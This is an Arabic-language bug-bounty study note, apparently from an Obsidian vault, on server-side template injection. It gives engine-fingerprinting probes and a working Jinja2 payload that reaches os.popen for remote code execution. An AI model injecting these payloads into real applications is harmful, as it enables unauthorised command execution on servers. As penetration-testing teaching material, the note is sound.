> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/04-command-injection-and-ssti/README|📁 04-command-injection-and-ssti]]

---

# 🧬 حقن محركات القوالب والوصول لـ RCE (SSTI)

> **المرحلة**: 07.4 | **الخطورة**: Critical | **متوسط المكافأة**: $2,500 - $10,000

---

## ⚡ شجرة الكشف السريع (Detection Polyglot)
احقن: `${{<%[%'"}}%\`
أو احقن العمليات الحسابية:
- `${7*7}` -> إذا ظهر `49` فالمحرك غالباً (Java / Spring / Freemarker).
- `{{7*7}}` -> إذا ظهر `49` فالمحرك غالباً (Python Jinja2 / PHP Twig).
- `{{7*'7'}}` -> إذا ظهر `7777777` فالمحرك Jinja2، وإذا ظهر `49` فالمحرك Twig!

---

## 💥 استغلال Jinja2 (Python) لتنفيذ أوامر RCE:
```jinja2
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```
